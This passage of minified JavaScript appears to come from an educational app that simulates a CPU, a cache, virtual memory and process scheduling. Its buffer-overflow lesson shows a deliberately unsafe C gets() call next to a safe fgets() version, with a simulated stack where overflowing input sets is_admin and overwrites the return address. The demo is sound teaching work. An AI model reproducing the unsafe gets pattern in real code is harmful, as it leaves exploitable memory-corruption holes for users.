bytes, big-endian",W>3?E.getUint32(M).toLocaleString("en"):"-"],["As text",String.fromCharCode(...r.slice(M,Math.min($+1,M+64))).replace(/[^\x20-\x7e]/g,"·")]]:[],U=a&&u.has(a);K(y).append(i("h3",{},"Data inspector"),i("dl",{},z.map(([x,N])=>[i("dt",{},x),i("dd",{},String(N))])),a?i("button.btn.sm",{type:"button",class:U?"":"warnb",onClick:()=>{U?u.delete(a):u.add(a),V(U?"tick":"snap"),n?.set("hex.flagged",[...u].map(de).sort().join(",")),P(),S()}},U?"Remove the mark":"Mark as suspicious"):""),K(b).append(a?`${Be(o,a)}    ${r.length.toLocaleString("en")} bytes`:"Choose a file on the left")};f.addEventListener("scroll",()=>S(),{passive:!0});let v=!1;f.addEventListener("pointerdown",M=>{let $=M.target.dataset.o;$!==void 0&&(v=!0,M.shiftKey?G(l,+$):G(+$,+$),f.focus(),M.preventDefault())}),f.addEventListener("pointermove",M=>{if(!v)return;let $=document.elementFromPoint(M.clientX,M.clientY);$?.dataset?.o!==void 0&&+$.dataset.o!==d&&G(l,+$.dataset.o)});let k=()=>{v=!1};addEventListener("pointerup",k),f.addEventListener("keydown",M=>{let $={ArrowLeft:-1,ArrowRight:1,ArrowUp:-16,ArrowDown:16,PageDown:256,PageUp:-256}[M.key];if($){M.preventDefault();let E=Math.max(0,Math.min(r.length-1,d+$));M.shiftKey?G(l,E):G(E,E),j(E)}M.key==="Home"&&(M.preventDefault(),G(0,0),j(0))});let I=new ResizeObserver(()=>a&&S());I.observe(f),P(),t.args?.path?_(t.args.path):R(0,0);let q=o.vfs.on(P);return{open:M=>_(M.path),close:()=>{q(),I.disconnect(),removeEventListener("pointerup",k)}}}};var Vs={"sum.asm":`; Adds 5 + 4 + 3 + 2 + 1
        MOV A, 0      ; A holds the total
        MOV B, 5      ; B counts down
loop:   ADD A, B
        SUB B, 1
        JNZ loop      ; not zero yet? go again
        OUT A
        HLT
`,"checkout.asm":`; Should show 42: the price (40) plus delivery (2)
; Something is wrong with it.
        LOAD A, [price]
        LOAD B, [post]
        SUB A, B
        OUT A
        HLT
price:  DB 40
post:   DB 2
`,"wallet.asm":`; A wallet kept in one byte.
; It holds 200 coins and receives 50 more.
        MOV A, 200
        ADD A, 50
        OUT A
        HLT
`,"my-own.asm":`; Write your own. Instructions are listed under the editor.
        MOV A, 1
        OUT A
        HLT
`},De=["A","B","C","D"];function Js(e){let t=e.split(`
`).map((u,m)=>({n:m,t:u.replace(/;.*/,"").trim()})).filter(u=>u.t),o={},n=0,s=[],r=(u,m)=>{let f=new Error(m);throw f.line=u,f};for(let u of t){let m=u.t,f=/^(\w+):\s*(.*)$/.exec(m);if(f&&(o[f[1].toLowerCase()]!==void 0&&r(u.n,`The label "${f[1]}" is used twice`),o[f[1].toLowerCase()]=n,m=f[2]),!m)continue;let[w,...g]=m.split(/\s+/),y=g.join(" ").split(",").map(b=>b.trim()).filter(Boolean);s.push({n:u.n,op:w.toUpperCase(),a:y,at:n}),n+=w.toUpperCase()==="DB"?y.length:2}n>64&&r(0,"The program is too long. This computer has 64 bytes of memory");let a=new Uint8Array(64),l={},d=(u,m,f=255)=>{let w;return/^0x[0-9a-f]+$/i.test(m)?w=parseInt(m,16):/^\d+$/.test(m)?w=+m:/^'.'$/.test(m)?w=m.charCodeAt(1):o[m?.toLowerCase()]!==void 0?w=o[m.toLowerCase()]:r(u,`"${m}" is not a number or a label`),w>f&&r(u,`${m} does not fit. One byte holds 0 to 255`),w},c=(u,m)=>{let f=De.indexOf((m??"").toUpperCase());return f<0&&r(u,`"${m??""}" is not a register. Use A, B, C or D`),f},h=u=>De.includes((u??"").toUpperCase()),p=(u,m)=>{let f=/^\[(\w+)\]$/.exec(m??"");return f||r(u,"Memory addresses go in square brackets, like [price]"),d(u,f[1],63)};for(let{n:u,op:m,a:f,at:w}of s){let g=0,y=0,b=0,C=H=>{f.length!==H&&r(u,`${m} needs ${H} value${H===1?"":"s"}, separated by a comma`)};switch(m){case"DB":f.forEach((H,A)=>{a[w+A]=d(u,H)});continue;case"HLT":C(0);break;case"MOV":C(2),y=c(u,f[0]),h(f[1])?(g=2,b=c(u,f[1])):(g=1,b=d(u,f[1]));break;case"ADD":C(2),y=c(u,f[0]),h(f[1])?(g=4,b=c(u,f[1])):(g=3,b=d(u,f[1]));break;case"SUB":C(2),y=c(u,f[0]),h(f[1])?(g=6,b=c(u,f[1])):(g=5,b=d(u,f[1]));break;case"CMP":C(2),y=c(u,f[0]),h(f[1])?(g=15,b=c(u,f[1])):(g=7,b=d(u,f[1]));break;case"JMP":case"JZ":case"JNZ":case"JC":C(1),g={JMP:8,JZ:9,JNZ:10,JC:14}[m],b=d(u,f[0],63);break;case"LOAD":C(2),g=11,y=c(u,f[0]),b=p(u,f[1]);break;case"STORE":C(2),g=12,b=p(u,f[0]),y=c(u,f[1]);break;case"OUT":C(1),g=13,y=c(u,f[0]);break;default:r(u,`"${m}" is not an instruction this CPU knows`)}a[w]=g<<4|y,a[w+1]=b,l[w]=u}return{mem:a,map:l,size:n}}var Mn=(e,t)=>{let o=e>>4,n=De[e&3];return{0:"HLT",1:`MOV ${n}, ${t}`,2:`MOV ${n}, ${De[t&3]}`,3:`ADD ${n}, ${t}`,4:`ADD ${n}, ${De[t&3]}`,5:`SUB ${n}, ${t}`,6:`SUB ${n}, ${De[t&3]}`,7:`CMP ${n}, ${t}`,8:`JMP ${t}`,9:`JZ ${t}`,10:`JNZ ${t}`,11:`LOAD ${n}, [${t}]`,12:`STORE [${t}], ${n}`,13:`OUT ${n}`,14:`JC ${t}`,15:`CMP ${n}, ${De[t&3]}`}[o]},En={title:"CPU Lab",w:1e3,h:600,min:[520,380],desc:"processor assembly registers",create(e,t){let o=t.state,n={...Vs},s="sum.asm",r=null,a=0,l=0,d=4,c=0,h=!1,p=i("textarea.cp-ta",{spellcheck:!1,ariaLabel:"Program",wrap:"off"}),u=i("div.cp-gut"),m=i("div.cp-tabs",{role:"tablist"}),f=i("div.cp-msg",{role:"status"}),w=i("div.cp-out"),g=i("div.cp-ram"),y=i("div.cp-regs"),b=i("div.cp-ph");p.dataset.focus="";let C=oe("svg",{viewBox:"0 0 420 250",class:"cp-dia",role:"img","aria-label":"CPU diagram"}),H=(W,z,U,x,N)=>{let F=oe("text",{x:W+U/2,y:z+x-9,"text-anchor":"middle",class:"v"}),T=oe("g",{class:"bx"},oe("rect",{x:W,y:z,width:U,height:x,rx:7}),oe("text",{x:W+U/2,y:z+14,"text-anchor":"middle",class:"l"},N),F);return T.val=F,T},A={fetchA:"M110 46H372V92",fetchD:"M372 128V152H232V122",dec:"M178 98H120V170",exR:"M232 122V206",exA:"M290 206H316",mem:"M232 206V228H372V128"},P={};for(let[W,z]of Object.entries(A))P[W]=oe("path",{d:z,class:"bus"}),C.append(P[W]);let _={pc:H(2,24,108,44,"Program counter"),ir:H(178,76,108,46,"Instruction"),cu:H(66,170,108,46,"Control unit"),rg:H(190,184,100,44,"Registers"),alu:H(316,184,88,44,"ALU"),ram:H(330,92,84,36,"Memory")};C.append(...Object.values(_));let G=oe("circle",{r:5,class:"dot",opacity:0});C.append(G);let j=(W,z)=>{for(let D of Object.values(_))D.classList.remove("hot");for(let D of Object.values(P))D.classList.remove("hot");if(z.forEach(D=>_[D].classList.add("hot")),W.forEach(D=>P[D].classList.add("hot")),ve()||d>8||!W.length)return;let U=P[W[0]],x=U.getTotalLength(),N=performance.now(),F=260,T=D=>{let Y=Math.min(1,(D-N)/F),J=U.getPointAtLength(x*Y);G.setAttribute("cx",J.x),G.setAttribute("cy",J.y),G.setAttribute("opacity",Y<1?1:0),Y<1?requestAnimationFrame(T):W[1]&&j(W.slice(1),z)};requestAnimationFrame(T)},O=()=>{I(),a=0,c=0;try{r={...Js(p.value),r:[0,0,0,0],pc:0,ir:null,z:!1,c:!1,halt:!1,out:[],n:0,hit:null},n[s]=p.value,S("Ready. Press Step to do one part of the cycle, or Run.")}catch(W){r=null,S(`Line ${W.line+1}: ${W.message}.`,!0),u.children[W.line]?.classList.add("err")}return M(),!!r},S=(W,z)=>{K(f).append(W),f.classList.toggle("bad",!!z)},R=W=>{if(!r&&!O())return!1;if(r.halt)return S("The CPU has halted. Press Reset to start again."),!1;if(r.hit=null,a===0){if(r.pc>62)return r.halt=!0,S("The program ran off the end of memory. Is there an HLT?",!0),V("bad"),!1;r.ir=[r.mem[r.pc],r.mem[r.pc+1]],r.last=r.pc,S(`Fetch. Read the two bytes at address ${r.pc}: ${r.ir.map(z=>z.toString(16).toUpperCase().padStart(2,"0")).join(" ")}. The program counter moves on to ${r.pc+2}.`),r.hitR=[r.pc,r.pc+1],r.pc+=2,j(["fetchA","fetchD"],["pc","ram","ir"])}else a===1?(r.hitR=[],S(`Decode. The control unit reads ${r.ir[0].toString(16).toUpperCase().padStart(2,"0")} ${r.ir[1].toString(16).toUpperCase().padStart(2,"0")} as: ${Mn(...r.ir)}.`),j(["dec"],["ir","cu"])):v();return W&&(c++,c>=3&&a===2&&o?.set("cpu.stepped")),a=(a+1)%3,M(),!r.halt},v=()=>{let[W,z]=r.ir,U=W>>4,x=W&3,N=(D,Y=!0)=>{r.c=D>255||D<0;let J=D&255;return r.z=J===0,Y&&(r.r[x]=J,r.hit=x),r.c&&(o?.set("cpu.carry"),s==="wallet.asm"&&U<5&&o?.set("cpu.wrapped")),J},F=D=>{D&&(r.pc=z),S(D?`Execute. The condition holds, so the program counter jumps to ${z}.`:"Execute. The condition does not hold, so carry on with the next instruction."),j([],["cu","pc"])};r.n++;let T=r.r[x];switch(U){case 0:r.halt=!0,S(`Execute. Halt. The program ran ${r.n} instructions.`),V("tick"),o?.set("cpu.halted",s),l&&I();break;case 1:r.r[x]=z,r.hit=x,S(`Execute. Put ${z} in register ${De[x]}.`),j(["exR"],["ir","rg"]);break;case 2:r.r[x]=r.r[z&3],r.hit=x,S(`Execute. Copy ${De[z&3]} into ${De[x]}.`),j(["exR"],["rg"]);break;case 3:case 4:{let D=U===3?z:r.r[z&3],Y=N(T+D);S(`Execute. The ALU adds ${T} + ${D} = ${T+D}.${r.c?` That needs nine bits. Only eight fit, so ${De[x]} becomes ${Y} and the carry flag turns on.`:""}`,r.c),j(["exA"],["rg","alu"]);break}case 5:case 6:{let D=U===5?z:r.r[z&3],Y=N(T-D);S(`Execute. The ALU subtracts ${T} - ${D} = ${T-D}.${r.c?` Below zero does not fit in a byte, so it wraps round to ${Y}.`:""}${r.z?" The result is zero, so the zero flag turns on.":""}`,r.c),j(["exA"],["rg","alu"]);break}case 7:case 15:{let D=U===7?z:r.r[z&3];N(T-D,!1),S(`Execute. Compare ${T} with ${D}. ${r.z?"They are equal: zero flag on.":"They differ: zero flag off."}`),j(["exA"],["rg","alu"]);break}case 8:F(!0);break;case 9:F(r.z);break;case 10:F(!r.z);break;case 14:F(r.c);break;case 11:r.r[x]=r.mem[z],r.hit=x,r.hitR=[z],S(`Execute. Load the byte at address ${z} (${r.mem[z]}) into ${De[x]}.`),j(["mem"],["ram","rg"]);break;case 12:r.mem[z]=r.r[x],r.hitR=[z],S(`Execute. Store ${De[x]} (${r.r[x]}) at address ${z}.`),j(["mem"],["rg","ram"]);break;case 13:r.out.push(r.r[x]),V("tick"),S(`Execute. Send ${r.r[x]} to the display.`),j([],["rg"]),o?.set("cpu.out:"+s,r.r[x]),s==="checkout.asm"&&r.r[x]===42&&/LOAD\s+A\s*,\s*\[price\]/i.test(p.value)&&/price:\s*DB\s+40/i.test(p.value)&&o?.set("cpu.fixed");break;default:}r.n>4e3&&l&&(I(),S("Stopped after 4,000 instructions. This looks like an endless loop.",!0))},k=()=>{if(l)return I();if((!r||r.halt)&&!O())return;K(q).append(ae("pause",16)," Pause");let W=()=>{let z=d>30?6:1;for(;z--;)if(!R(!1)){I();return}l=setTimeout(W,1e3/Math.min(d,60))};l=setTimeout(W,0)},I=()=>{clearTimeout(l),l=0,K(q).append(ae("play",16)," Run")},q=i("button.btn.sm.pri",{type:"button",onClick:k}),M=()=>{let W=p.value.split(`
`).length;u.childElementCount!==W&&K(u).append(...Array.from({length:W},(U,x)=>i("i",{},x+1))),r&&[...u.children].forEach((U,x)=>{U.className=r.map[a===0?r.pc:r.last]===x&&!r.halt?"now":""}),K(b).append(...["Fetch","Decode","Execute"].map((U,x)=>i("span",{class:r&&!r.halt&&a===x?"next":""},U)));let z=r??{r:[0,0,0,0],pc:0,z:!1,c:!1,out:[],mem:new Uint8Array(64)};_.pc.val.textContent=z.pc,_.ir.val.textContent=r?.ir?Mn(...r.ir):"-",_.cu.val.textContent=r?.halt?"halted":["fetch","decode","execute"][a],_.rg.val.textContent="A B C D",_.alu.val.textContent="+ - =",_.ram.val.textContent="",K(y).append(...De.map((U,x)=>i("span.cp-reg",{class:r?.hit===x?"hot":""},i("small",{},U),i("b",{},z.r[x]),i("code",{},z.r[x].toString(2).padStart(8,"0")))),i("span.cp-fl",{class:z.z?"on":""},"Zero"),i("span.cp-fl",{class:z.c?"on bad":""},"Carry")),K(w).append(i("small",{},"Display"),i("b",{},z.out.length?z.out.slice(-6).join("  "):"-")),K(g).append(...[...z.mem].map((U,x)=>i("i",{title:`Address ${x}: ${U}`,class:`${r&&x<r.size?"used":""} ${r&&x===r.pc&&!r.halt?"pc":""} ${r?.hitR?.includes(x)?"hot":""}`},U.toString(16).toUpperCase().padStart(2,"0"))))},$=W=>{n[s]=p.value||n[s],s=W,p.value=n[W],K(m).append(...Object.keys(n).map(z=>i("button",{type:"button",role:"tab",ariaSelected:String(z===s),class:z===s?"on":"",onClick:()=>$(z)},z))),r=null,O()};p.addEventListener("input",()=>{I(),r=null,a=0,K(w),M(),S("Changed. Press Step or Run to load it.")}),p.addEventListener("scroll",()=>{u.style.transform=`translateY(${-p.scrollTop}px)`}),p.addEventListener("keydown",W=>{W.key==="Tab"&&(W.preventDefault(),p.setRangeText("        ",p.selectionStart,p.selectionEnd,"end"))});let E=i("details.cp-ref",{},i("summary",{},"Instructions"),i("table",{},[["MOV A, 5","Put a number, or another register, in A"],["ADD A, B","Add to A. SUB subtracts"],["CMP A, 5","Compare. Sets the zero flag if equal"],["JMP loop","Jump. JZ if zero, JNZ if not zero, JC if carry"],["LOAD A, [x]","Read memory into A"],["STORE [x], A","Write A to memory"],["OUT A","Show A on the display"],["x: DB 40","Keep the byte 40 at the label x"],["HLT","Stop"]].map(([W,z])=>i("tr",{},i("td",{},i("code",{},W)),i("td",{},z)))));return e.append(i("div.cp",{},i("div.cp-l",{},m,i("div.cp-ed",{},i("div.cp-gw",{},u),p),E),i("div.cp-r",{},i("div.cp-ctl",{},i("button.btn.sm",{type:"button",onClick:()=>{I(),R(!0),V("tick")}},ae("step",16)," Step"),q,i("button.btn.sm",{type:"button",onClick:O},ae("reset",16)," Reset"),i("label.cp-sp",{},"Speed",i("input",{type:"range",min:1,max:60,value:4,ariaLabel:"Speed",onInput:W=>{d=+W.target.value}}))),b,C,f,i("div.cp-row",{},y,w),i("div.cp-rh",{},"Memory, 64 bytes"),g))),p.value=n[s],$(s),I(),{close:I}}};var Zs=[["CPU register","0.3 ns","1 second","inside the core"],["L1 cache","1 ns","3 seconds","64 KB per core"],["L2 cache","4 ns","13 seconds","1 MB per core"],["L3 cache","15 ns","50 seconds","32 MB, shared by the cores"],["RAM","80 ns","over 4 minutes","16 GB or more"],["NVMe SSD","80 µs","3 days","1 TB"],["Hard disk","8 ms","10 months","4 TB"],["Server on another continent","150 ms","16 years","the internet"]],Xs=[4,1,6,0,7,3,5,2],Ln={title:"Speed Ladder",w:860,h:580,min:[420,360],desc:"cache memory speed latency",create(e,t){let o=t.state,n=[...Xs],s=!1,r=0,a=i("ol.sl-l"),l=i("p.sl-n",{role:"status"},"Drag the rows so the fastest is at the top. Then check your order."),d=i("div.sl-p"),c=()=>{K(a).append(...n.map((O,S)=>{let[R,v,k,I]=Zs[O],q=$=>{let E=S+$;E<0||E>7||([n[S],n[E]]=[n[E],n[S]],V("tick"),c(),a.children[E].focus())},M=i("li",{tabIndex:0,class:s?"ok":"",ariaLabel:`${R}, position ${S+1}. Use the arrow keys to move it.`,onKeydown:$=>{s||($.key==="ArrowUp"||$.key==="ArrowDown")&&($.preventDefault(),q($.key==="ArrowUp"?-1:1))},onPointerdown:$=>{if(s)return;let E=M.offsetHeight+6,W=S;$e($,{start:()=>M.classList.add("dragging"),move:(z,U)=>{M.style.transform=`translateY(${U}px)`,W=Math.max(0,Math.min(7,Math.round(S+U/E))),[...a.children].forEach((x,N)=>{x!==M&&(x.style.transform=N>S&&N<=W?`translateY(${-E}px)`:N<S&&N>=W?`translateY(${E}px)`:"")})},end:(z,U)=>{U&&(n.splice(W,0,n.splice(S,1)[0]),V("snap")),c()}})}},ae("grid",14),i("b",{},R),i("span.dim",{},I),s&&i("span.sl-t",{},v),s&&i("span.sl-w",{},k));return M}))},p=i("button.btn.pri",{type:"button",onClick:()=>{if(n.findIndex((S,R)=>S!==R)<0)s=!0,V("good"),l.textContent="Right. The last column stretches time: if one CPU step took one second, this is how long the CPU would wait.",o?.set("cache.sorted"),c(),p.hidden=!0;else{V("bad");let S=n.filter((R,v)=>R===v).length;l.textContent=`${S} of 8 are in the right place. Rule of thumb: the closer to the CPU and the smaller, the faster.`,he(a,[{translate:"0"},{translate:"-5px"},{translate:"5px"},{translate:"0"}],{duration:200})}}},"Check the order"),u=16,m=4,f=8,w=i("div.cs-g"),g=i("div.cs-c"),y=i("div.cs-s"),b=i("p.sl-n",{role:"status"},"Pick a way to walk through the data and run it."),C=Array.from({length:u*u},()=>i("i"));w.append(...C);let H="row",A={row:["Row by row",()=>Array.from({length:256},(O,S)=>S)],col:["Column by column",()=>Array.from({length:256},(O,S)=>S%16*16+(S>>4))],rnd:["At random",()=>{let O=7;return Array.from({length:256},()=>(O=O*1103515245+12345&2147483647,(O>>8)%256))}],small:["A small area, 8 times over",()=>Array.from({length:256},(O,S)=>S%32)]},P=()=>{clearTimeout(r);let O=A[H][1]();for(let q of C)q.className="";let S=[],R=0,v=0,k=()=>{K(g).append(...Array.from({length:f},(M,$)=>{let E=S[$];return i("span",{class:E==null?"":"full"},E==null?"empty":`cells ${E*m} to ${E*m+3}`)}));let q=R*1+(v-R)*80;K(y).append(i("span",{},i("small",{},"Hits"),i("b.okc",{},R)),i("span",{},i("small",{},"Misses"),i("b.badc",{},v-R)),i("span",{},i("small",{},"Hit rate"),i("b",{},v?Math.round(R/v*100)+"%":"-")),i("span",{},i("small",{},"Time spent waiting"),i("b",{},q.toLocaleString("en")+" ns")))},I=()=>{for(let q=0;q<(ve()?64:3)&&v<256;q++,v++){let M=Math.floor(O[v]/m),$=S.indexOf(M),E=$>=0;E&&(R++,S.splice($,1)),S.unshift(M),S.length>f&&S.pop();let W=C[O[v]];W.className="",W.offsetWidth,W.className=E?"hit":"miss"}if(k(),v<256)r=setTimeout(I,22);else{let q=Math.round(R/256*100);o?.set("cache."+H,q),V(q>70?"good":"tick"),b.textContent={row:"Neighbours are fetched together in lines of four, so after each miss the next three reads are hits.",col:"Each step lands in a different line. By the time you come back, the line has been thrown out. Same data, same amount of work, about four times slower.",rnd:"Random jumps give the cache nothing to predict, so almost every read goes all the way to RAM.",small:"All of it fits in the cache. After the first pass, everything is already there."}[H]}};I()},_=i("div.seg.wrap",{},Object.entries(A).map(([O,[S]])=>i("button",{type:"button",class:O===H?"on":"",onClick:R=>{H=O;for(let v of R.currentTarget.parentNode.children)v.classList.toggle("on",v===R.currentTarget);P()}},S))),G={ladder:i("div.sl",{},i("h2",{},"How far away is the data?"),l,a,p),cache:i("div.cs",{},i("h2",{},"Watch a cache work"),i("p.dim",{},"The program reads 256 numbers from RAM. The cache holds only 8 lines of 4. Green was already in the cache. Orange had to come from RAM."),_,i("div.cs-m",{},w,i("div",{},i("small.dim",{},"In the cache, newest first"),g)),y,b)},j=i("div.apptabs",{role:"tablist"},[["ladder","Speed ladder"],["cache","Cache simulator"]].map(([O,S],R)=>i("button",{type:"button",role:"tab",class:R?"":"on",onClick:v=>{for(let k of j.children)k.classList.toggle("on",k===v.currentTarget);K(d).append(G[O])}},S)));return e.append(j,d),d.append(G.ladder),c(),K(y),{close:()=>clearTimeout(r)}}};var lt=(e,t=2)=>e.toString(16).toUpperCase().padStart(t,"0"),_n={title:"Memory Inspector",w:900,h:580,min:[440,340],desc:"ram stack pages overflow address",create(e,t){let o=t.state,n=i("div.mi-p"),s=2147357184,r=[77,105,114,97,0,0,0,0,57,5,0,0,1,0,0,0,52,18,64,0,0,0,0,0,255,255,255,255,42,0,0,0],a=[["name",0,8,"text"],["score",8,4,"int"],["level",12,1,"byte"],["next",16,8,"pointer"],["balance",24,4,"signed"],["answer",28,4,"int"]],l=0,d=i("div.mi-g"),c=i("div.mi-i"),h=()=>{let[I,q,M,$]=a[l];K(d).append(...[0,8,16,24].map(z=>i("div.mi-r",{},i("code.a",{},"0x"+lt(s+z,8)),r.slice(z,z+8).map((U,x)=>{let N=z+x,F=a.findIndex(T=>N>=T[1]&&N<T[1]+T[2]);return i("button",{type:"button",class:F===l?"on":F<0?"free":"",title:F<0?"unused":a[F][0],onClick:()=>{F>=0&&(l=F,h())}},lt(U))}),i("code.t",{},r.slice(z,z+8).map(U=>U>31&&U<127?String.fromCharCode(U):"·").join("")))));let E=r.slice(q,q+M),W={text:'"'+String.fromCharCode(...E.filter(Boolean))+'"',int:"?",byte:E[0],pointer:"0x"+lt(E.reduceRight((z,U)=>z*256+U,0),8),signed:"-1"}[$];K(c).append(i("h3",{},I),i("p",{},i("code",{},E.map(z=>lt(z)).join(" "))),i("p.dim",{},{text:"Text is one byte per letter. A zero byte marks the end.",int:"A whole number in 4 bytes. This CPU stores the smallest byte first. That is called little-endian, so read the bytes from right to left.",byte:"One byte is enough for a small number.",pointer:"A pointer is a number that says where something else is in memory.",signed:"All ones. For a signed number that means -1."}[$]),i("p",{},"Value: ",i("b",{},W==="?"?I==="score"?"work it out":42:W))),o?.set("mem.var",I)},p=i("div",{},i("h2",{},"Thirty-two bytes of a running game"),i("p.dim",{},"Click a byte to see which variable it belongs to."),i("div.mi-2",{},d,c)),u=4209168,m=[[1024,179,"r-x","program code"],[1025,180,"r-x","program code"],[1026,287,"r--","constants"],[1027,498,"rw-","global data"],[1028,null,"rw-","swapped out to disk"],[2047,92,"rw-","stack"]],f=null,w=i("table.mi-t"),g=i("div.mi-res",{role:"status"}),y=i("input",{placeholder:"0x........",spellcheck:!1,ariaLabel:"Physical address",onKeydown:I=>{I.key==="Enter"&&b()}}),b=()=>{let I=parseInt(y.value.replace(/^0x/i,""),16);I===2042384?(V("good"),K(g).append("Right. The frame number changes, the offset stays the same."),o?.set("mem.translated")):(V("bad"),K(g).append(Number.isNaN(I)?"Type a hex address, like 0x00123ABC.":"Not quite. Swap the page number 403 for its frame number, and keep the last three digits."))},C=()=>{K(w).append(i("tr",{},["Page","Frame in RAM","Rights","Holds"].map(I=>i("th",{},I))),...m.map(([I,q,M,$],E)=>i("tr",{tabIndex:0,class:f===E?"on":"",onClick:()=>H(E),onKeydown:W=>W.key==="Enter"&&H(E)},i("td",{},i("code",{},lt(I,5))),i("td",{},i("code",{},q==null?"not in RAM":lt(q,5))),i("td",{},i("code",{},M)),i("td",{},$))))},H=I=>{f=I,C();let[q,M]=m[I];K(g).append(q===1027?"That is the row. Page 00403 lives in frame 001F2.":M==null?"This page is on disk. Touching it causes a page fault: the kernel pauses the program, loads the page, then lets it carry on.":`Page ${lt(q,5)} is a different page. Look for the page number of the address above.`),q===1027&&o?.set("mem.row"),M==null&&o?.set("mem.fault")},A=i("div",{},i("h2",{},"Where is it really?"),i("p.dim",{},"Programs use virtual addresses. The CPU looks each page up in a table to find the real place in RAM. Pages are 4 KB, so the last three hex digits are the offset inside the page."),i("div.mi-va",{},i("span",{},i("small",{},"Virtual address"),i("code",{},"0x",i("b.p",{},"00403"),i("b.o",{},"A10"))),i("span",{},i("small",{},"Page"),i("code",{},i("b.p",{},"00403"))),i("span",{},i("small",{},"Offset"),i("code",{},i("b.o",{},"A10")))),w,i("div.mi-ans",{},i("label",{},"Physical address ",y),i("button.btn.sm.pri",{type:"button",onClick:b},"Check")),g),P=!1,_=i("div.mi-st"),G=i("div.mi-v",{role:"status"}),j=i("pre.mi-c"),O=i("input.mi-in",{placeholder:"Type a name",spellcheck:!1,maxLength:28,ariaLabel:"Name",onInput:()=>S()});O.dataset.focus="";let S=I=>{let q=[...new TextEncoder().encode(O.value)],M=P?q.slice(0,15):q,$=new Uint8Array(32);$.set([104,17,64,0],20),$[24]=0,[...M,0].slice(0,32).forEach((U,x)=>{$[x]=U}),M.length<20&&$.set([104,17,64,0],20);let E=$[16]|$[17]|$[18]|$[19],W=$[20]!==104||$[21]!==17||$[22]!==64,z=[["name[16]",0,16,"room for 15 letters and an end mark"],["is_admin",16,4,E?`now ${new DataView($.buffer).getInt32(16,!0).toLocaleString("en")}: anything but 0 means yes`:"0 means no"],["return address",20,4,W?"overwritten: the program would crash":"where to go back to"]];K(_).append(...z.map(([U,x,N,F],T)=>i("div.mi-z",{class:T===1&&E||T===2&&W?"hit":""},i("div.mi-zl",{},i("b",{},U),i("small",{},F)),i("div.mi-zb",{},[...$.slice(x,x+N)].map((D,Y)=>i("i",{class:x+Y<M.length?T?"over":"in":""},i("b",{},D>31&&D<127&&x+Y<M.length?String.fromCharCode(D):"·"),lt(D))))))),K(j).append(...P?[`char name[16];
int  is_admin = 0;

`,i("mark.g",{},"fgets(name, sizeof name, stdin);"),`   // stops at 15
if (is_admin) open_admin_panel();`]:[`char name[16];
int  is_admin = 0;

`,i("mark",{},"gets(name);"),`                        // never checks the length
if (is_admin) open_admin_panel();`]),I&&(K(G),W&&!P?(V("bad"),G.className="mi-v bad",G.append(i("b",{},"Program crashed")," The return address was overwritten, so the CPU jumped to nonsense. Attackers replace it with an address they choose."),o?.set("mem.crash")):E?(V("rabbit"),G.className="mi-v bad",G.append(i("b",{},"Welcome to the admin panel")," You never typed a password. The letters after the sixteenth landed in is_admin."),o?.set("mem.overflow")):(V("tick"),G.className="mi-v",G.append(i("b",{},`Hello, ${O.value.slice(0,15)||"stranger"}`)," You are signed in as a normal user."),P&&q.length>16&&o?.set("mem.fixed")))},R=i("button.sw",{type:"button",role:"switch",ariaChecked:"false",ariaLabel:"Use the safe version",onClick:()=>{P=!P,R.classList.toggle("on",P),R.setAttribute("aria-checked",P),V("tick"),K(G),G.className="mi-v",S()}},i("i")),v=i("div",{},i("h2",{},"One missing length check"),i("div.mi-2",{},i("div",{},j,i("div.mi-ans",{},O,i("button.btn.sm.pri",{type:"button",onClick:()=>S(!0)},"Sign in")),i("label.mi-sw",{},R," Use the safe version"),G),i("div",{},i("small.dim",{},"The stack, low addresses first"),_)));O.addEventListener("keydown",I=>I.key==="Enter"&&S(!0));let k=i("div.apptabs",{role:"tablist"},[["Read memory",p],["Address translation",A],["Buffer overflow",v]].map(([I,q],M)=>i("button",{type:"button",role:"tab",class:M?"":"on",onClick:$=>{for(let E of k.children)E.classList.toggle("on",E===$.currentTarget);K(n).append(q)}},I)));e.append(k,n),n.append(p),h(),C(),S()}};var eo=[["backup",0,20,"#5e7387"],["music",1,4,"#8a55d7"],["mouse click",2,1,"#dc5a48"],["browser",3,6,"#2f7fd6"],["spell check",5,3,"#2e9e5b"]];function Qs(e,t){let o=eo.map(([h,p,u],m)=>({i:m,n:h,a:p,b:u,left:u,first:null,end:0})),n=[],s=0,r=[],a=0,l=-1,d=new Set,c=h=>{for(let p of o)!d.has(p.i)&&p.a<=h&&(d.add(p.i),r.push(p))};for(c(0);o.some(h=>h.left);){if(!r.length){s++,c(s);continue}e==="sjf"&&r.sort((u,m)=>u.left-m.left||u.a-m.a);let h=r.shift(),p=e==="rr"?Math.min(t,h.left):h.left;l>=0&&l!==h.i&&a++,l=h.i,h.first??=s,n.push({i:h.i,s,e:s+p});for(let u=1;u<=p;u++)c(s+u);s+=p,h.left-=p,h.left?r.push(h):h.end=s}return{G:n,total:s,sw:a,resp:o.map(h=>h.first-h.a),wait:o.map(h=>h.end-h.a-h.b)}}var In={title:"Scheduler Lab",w:900,h:580,min:[440,340],desc:"threads cores scheduling race lock",create(e,t){let o=t.state,n=i("div.sc-p"),s="fcfs",r=2,a=0,l=i("div.sc-g"),d=i("table.mi-t"),c=i("p.sl-n",{role:"status"},"Choose a rule, then press Run."),h=()=>{clearTimeout(a);let v=Qs(s,r);K(l);let k=eo.map(([M,$,,E],W)=>{let z=i("div.sc-r",{},i("span.sc-n",{},M),i("div.sc-t",{},i("i.sc-a",{style:{left:$/v.total*100+"%"},title:`Arrives at ${$} ms`})));return l.append(z),z.lastChild});l.append(i("div.sc-x",{},i("span"),i("div",{},[0,.25,.5,.75,1].map(M=>i("small",{style:{left:M*100+"%"}},Math.round(v.total*M)+" ms")))));let I=0,q=()=>{let M=v.G[I++];if(!M)return p(v);let $=i("b",{style:{left:M.s/v.total*100+"%",width:(M.e-M.s)/v.total*100+"%",background:eo[M.i][3]},title:`${M.s} to ${M.e} ms`});k[M.i].append($),ve()||$.animate([{transform:"scaleX(0)"},{transform:"none"}],{duration:40+(M.e-M.s)*18}),a=setTimeout(q,ve()?0:40+(M.e-M.s)*18)};q()},p=v=>{V("tick"),K(d).append(i("tr",{},["Process","Arrives","Needs","First runs after","Total wait"].map(k=>i("th",{},k))),...eo.map(([k,I,q],M)=>i("tr",{class:M===2?"on":""},i("td",{},k),i("td",{},I+" ms"),i("td",{},q+" ms"),i("td",{},i("b",{},v.resp[M]+" ms")),i("td",{},v.wait[M]+" ms")))),c.textContent=`${v.sw} context switches. ${{fcfs:`The mouse click waited ${v.resp[2]} ms behind the backup. On a real desktop that feels 